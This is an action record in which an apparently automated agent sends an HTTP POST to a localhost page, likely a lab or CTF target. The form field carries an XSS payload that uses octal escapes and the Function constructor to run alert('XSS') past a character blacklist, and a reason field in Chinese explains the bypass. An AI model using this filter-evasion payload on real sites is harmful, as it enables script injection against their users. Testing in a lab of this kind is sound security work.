# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"利用八进制转义构造 fill/constructor/alert，经 Function 构造器执行 alert(`X\\\\123S`)，全部字符避开黑名单","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"name":"\";[]['fill']['constructor']('\\141\\154\\145\\162\\164(`X\\123S`)')()//"},"method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:32775/page"},"identifier":"post_xss_octal_escape"}
```

